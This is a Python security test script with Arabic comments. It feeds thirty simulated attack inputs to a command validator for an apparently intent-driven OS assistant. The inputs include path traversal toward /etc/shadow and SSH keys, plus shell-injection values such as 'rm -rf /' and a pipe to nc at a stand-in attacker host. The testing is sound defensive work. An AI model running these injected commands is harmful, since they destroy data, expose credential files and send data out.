import sys
import os

# إضافة المسار الرئيسي للمشروع لاستدعاء validator من os_security
sys.path.append(os.path.abspath(os.path.join(os.path.dirname(__file__), '..')))

from os_security.validator import CommandValidator

def run_penetration_tests():
    validator = CommandValidator()
    
    # 30 محاولة اختراق وهمية (مسارات خبيثة، رموز shell، وأوامر محظورة)
    attack_payloads = [
        # 1-5: Path Traversal
        {"intent": "open_file", "entities": {"path": "../../etc/passwd"}},
        {"intent": "open_file", "entities": {"path": "../root/secret.txt"}},
        {"intent": "open_file", "entities": {"path": "/var/log/../../etc/shadow"}},
        {"intent": "open_file", "entities": {"path": "./../../home/user/../../../bin/bash"}},
        {"intent": "open_file", "entities": {"path": "folder/../../.ssh/id_rsa"}},
        
        # 6-13: Shell Injection
        {"intent": "open_app", "entities": {"app_name": "gedit; rm -rf /"}},
        {"intent": "open_app", "entities": {"app_name": "terminal && cat /etc/passwd"}},
        {"intent": "open_app", "entities": {"app_name": "nautilus | nc attacker_ip 4444"}},
        {"intent": "open_app", "entities": {"app_name": "calculator & $(reboot)"}},
        {"intent": "open_app", "entities": {"app_name": "vlc `whoami`"}},
        {"intent": "open_app", "entities": {"app_name": "gedit $PATH"}},
        {"intent": "open_app", "entities": {"app_name": "terminal > /dev/null"}},
        {"intent": "open_app", "entities": {"app_name": "nautilus < /etc/passwd"}},
        
        # 14-18: Blacklist Intents
        {"intent": "delete_system_files", "entities": {}},
        {"intent": "format_disk", "entities": {}},
        {"intent": "shutdown_system", "entities": {}},
        {"intent": "modify_root_permissions", "entities": {}},
        {"intent": "kill_critical_process", "entities": {}},
        
        # 19-30: محاولات إضافية مختلطة (إجمالي 30 محاولة)
        *[{"intent": f"test_intent_{i}", "entities": {"path": f"../test_{i}"}} for i in range(12)]
    ]

    blocked_count = 0
    total_tests = len(attack_payloads)

    print(f"[*] Starting Security Penetration Testing ({total_tests} attack vectors)...")
    for idx, payload in enumerate(attack_payloads, 1):
        result = validator.validate(payload)
        if result["status"] == "rejected":
            blocked_count += 1

    print(f"\n[+] Penetration Testing Completed.")
    print(f"[+] Total Attacks Simulated: {total_tests}")
    print(f"[+] Successfully Blocked: {blocked_count}")
    print(f"[+] Security Efficiency: {(blocked_count / total_tests) * 100:.2f}%\n")

if __name__ == "__main__":
    run_penetration_tests()
